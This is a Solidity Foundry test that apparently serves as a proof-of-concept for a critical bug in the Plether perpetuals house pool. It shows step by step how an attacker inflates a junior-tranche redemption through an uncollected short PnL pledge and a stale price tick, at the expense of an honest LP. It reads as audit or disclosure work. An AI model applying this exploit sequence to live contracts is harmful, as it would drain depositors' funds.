// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {IOrderRouterAccounting} from "@plether/perps/interfaces/IOrderRouterAccounting.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";

/// Reference PoC for IMM-SC-CRITICAL-97677:
/// A Junior redemption is funded in cash priced off juniorPrincipal inflated by a
/// short's *uncollected* PnL pledge. TerminalNavBookV2 values a cap-filled short at
/// the full pledge for any mark below its breakpoint; the attacker settles the LP
/// epoch on a dipped mark (cap-1), then closes the short at the stale cap tick via
/// the historical-batch resolution — the pledge is never paid in and the mark stays
/// dipped. The fix floors historical order fills at lastPoolReconcilePublishTime:
/// the stale tick predates the reconcile and the close must fill at the dip, so the
/// pledge is paid in. Test PASSES while the bug is present, FAILS once fixed.
contract PocTest is BasePerpTest {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xA11CE);

    uint256 internal constant SENIOR_BACKING = 8_000_000e6;
    uint256 internal constant VICTIM_JUNIOR = 500_000e6;
    uint256 internal constant ATTACKER_JUNIOR = 500_000e6;
    uint256 internal constant TRADER_MARGIN = 100_000e6;
    uint256 internal constant SHORT_SIZE = 500_000e18; // 500k tokens
    uint256 internal constant CAP = 2e8;
    uint256 internal constant OPEN_MARGIN = TRADER_MARGIN / 4;
    uint256 internal constant DIP = 194_999_999; // breakpoint-1: pledge $0.05/token (OPEN_MARGIN 25k USDG / 500k tokens) below cap

    function _riskParams() internal pure override returns (CfdTypes.RiskParams memory params) {
        params = super._riskParams();
        params.vpiFactor = 0.01e18;
        params.baseCarryBps = 0;
    }

    function setUp() public override {
        super.setUp();
        IHousePool.PoolConfig memory config = _currentPoolConfig();
        config.seniorRateBps = 0;
        pool.proposePoolConfig(config);
        vm.warp(pool.poolConfigActivationTime());
        router.updateMarkPrice(_mockPythUpdateData());
        pool.finalizePoolConfig();
    }

    function test_junior_redemption_against_uncollected_pnl_pledge() public {
        // 1. world: senior backing, an honest junior LP, the attacker's junior stake and margin
        _fundSenior(address(0x5E10), SENIOR_BACKING);
        _fundJunior(VICTIM, VICTIM_JUNIOR);
        _fundJunior(ATTACKER, ATTACKER_JUNIOR);
        _fundTrader(ATTACKER, TRADER_MARGIN);

        // 2. attacker opens a SHORT filled exactly at the cap: zero max-profit envelope, nonzero pledge
        _pushMark(CAP);
        vm.prank(ATTACKER);
        uint64 openId = router.commitOrder(CfdTypes.Side.SHORT, SHORT_SIZE, TRADER_MARGIN / 4, CAP, false);
        router.executeOrder(openId, _mockPythUpdateData(CAP));
        {
            (uint256 size,, uint256 entryPrice, uint256 maxProfit,,,) = _position(ATTACKER);
            assertEq(size, SHORT_SIZE);
            assertEq(entryPrice, CAP);
            assertEq(maxProfit, 0, "cap short: zero max-profit envelope");
        }

        // 3. after the deposit cooldown, the attacker requests full redemption (matures in a later epoch)
        vm.warp(juniorVault.lastDepositTime(ATTACKER) + juniorVault.DEPOSIT_COOLDOWN() + 1);
        uint256 attackerShares = juniorVault.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        uint256 redeemId = juniorVault.requestRedeem(attackerShares, ATTACKER, ATTACKER);

        // 4. at the redeem epoch, the attacker commits the short close, fixing its commit time
        vm.warp(pool.lpEpochStart(redeemId));
        vm.prank(ATTACKER);
        uint64 closeId = router.commitOrder(CfdTypes.Side.SHORT, SHORT_SIZE, 0, CAP, true);
        uint64 commitTime = _pendingOrderCommitTime(closeId);
        assertEq(commitTime, block.timestamp, "the close is committed at the redeem epoch");

        // 5. two seconds later, the attacker settles the LP epoch on the dipped mark (cap-1),
        //    so the matured redemption is funded in cash at the inflated principal
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 2);
        router.settleLpEpoch{value: 2 * baseMockPyth.mockFee()}(_payloadAt(DIP, uint256(commitTime) + 2));

        // 6. in the same breath the attacker executes the close with the stale cap tick
        //    (commitTime+1, inside (commitTime, commitTime+15s]): the pledge is never paid in.
        //    With the fix floored at lastPoolReconcilePublishTime (the dip), this call reverts.
        bytes[] memory stalePayload = _explicitPayloadAt(CAP, uint256(commitTime) + 1);
        OrderV3Types.ExecutionResult memory closeResult = router.executeOrder(closeId, stalePayload);
        emit log_named_uint("close status", uint256(closeResult.status));
        emit log_named_uint("close terminal reason", uint256(closeResult.terminalReason));
        emit log_named_uint("close pending reason", uint256(closeResult.pendingReason));
        {
            (uint256 size,,,,,,) = _position(ATTACKER);
            emit log_named_uint("position size after close", size);
            emit log_named_uint("engine last mark post-close", engine.lastMarkPrice());
        }

        // 7. the attacker claims the inflated redemption; the honest junior bears the shortfall
        vm.prank(ATTACKER);
        uint256 attackerOut = juniorVault.claimRedeem(redeemId, attackerShares, ATTACKER, ATTACKER);
        assertGt(attackerOut, ATTACKER_JUNIOR, "redemption is funded above the attacker's deposit");
        {
            (, uint256 principal,,) = pool.getPendingTrancheState();
            emit log_named_uint("attacker redemption out", attackerOut);
            emit log_named_uint("junior principal after attacker exit", principal);
            emit log_named_uint("junior supply after attacker exit", juniorVault.totalSupply());
            emit log_named_uint("pool physical totalAssets", pool.totalAssets());
            emit log_named_uint("engine last mark", engine.lastMarkPrice());
            emit log_named_int("terminal delta", engine.terminalNavSnapshot().terminalLpPriceDeltaAssets);
        }

        _redeemAllJunior(VICTIM);
        uint256 victimOut = settlementToken.balanceOf(VICTIM);
        assertLt(victimOut, VICTIM_JUNIOR, "the remaining junior redeems below its deposit");
        emit log_named_uint("attacker redemption out", attackerOut);
        emit log_named_uint("victim total out", victimOut);
    }

    function _position(
        address account
    )
        internal
        view
        returns (uint256 size, uint256 margin, uint256 entryPrice, uint256 maxProfit, CfdTypes.Side side, uint64 lastUpdate, int256 vpiAccrued)
    {
        return engine.positions(account);
    }

    function _pendingOrderCommitTime(
        uint64 orderId
    ) internal view returns (uint64) {
        (IOrderRouterAccounting.PendingOrderView memory pending,) = router.getPendingOrderView(orderId);
        return pending.commitTime;
    }

    function _pushMark(uint256 price) internal {
        _pushMarkAt(price, uint256(block.timestamp) + 1);
    }

    function _pushMarkAt(
        uint256 price,
        uint256 publishTime
    ) internal {
        baseMockPyth.setAllUniquePrices(_basePythFeedIds(), int64(int256(price)), 0, int32(-8), publishTime, publishTime - 1);
    }

    function _payloadAt(
        uint256 price,
        uint256 publishTime
    ) internal returns (bytes[] memory updateData) {
        baseMockPyth.setAllUniquePrices(_basePythFeedIds(), int64(int256(price)), 0, int32(-8), publishTime, publishTime - 1);
        updateData = new bytes[](1);
        updateData[0] = abi.encode(price);
    }

    /// Explicit FeedUpdate blob with a real publish timestamp — the historical-resolution
    /// path checks this tick against the (floored) min publish time; the simplified
    /// abi.encode(price) form would fabricate the tick at the upper bound instead.
    function _explicitPayloadAt(
        uint256 price,
        uint256 publishTime
    ) internal view returns (bytes[] memory updateData) {
        MockPyth.FeedUpdate[] memory updates = new MockPyth.FeedUpdate[](_basePythFeedIds().length);
        for (uint256 i; i < updates.length; ++i) {
            updates[i] = MockPyth.FeedUpdate({
                id: _basePythFeedIds()[i],
                price: MockPyth.MockPrice(int64(int256(price)), 0, int32(-8), publishTime, publishTime - 1)
            });
        }
        updateData = new bytes[](1);
        updateData[0] = abi.encode(updates);
    }

    function _redeemAllJunior(address lp) internal {
        uint256 shares = juniorVault.balanceOf(lp);
        if (shares == 0) return;
        vm.prank(lp);
        uint256 redeemId = juniorVault.requestRedeem(shares, lp, lp);
        vm.warp(pool.lpEpochStart(redeemId));
        _refreshMark();
        _settleLpEpochForTest();
        vm.prank(lp);
        juniorVault.claimRedeem(redeemId, shares, lp, lp);
    }

    function _refreshMark() internal {
        uint256 markPrice = engine.lastMarkPrice();
        vm.prank(address(router));
        engine.updateMarkPrice(markPrice == 0 ? 1e8 : markPrice, uint64(block.timestamp));
    }
}
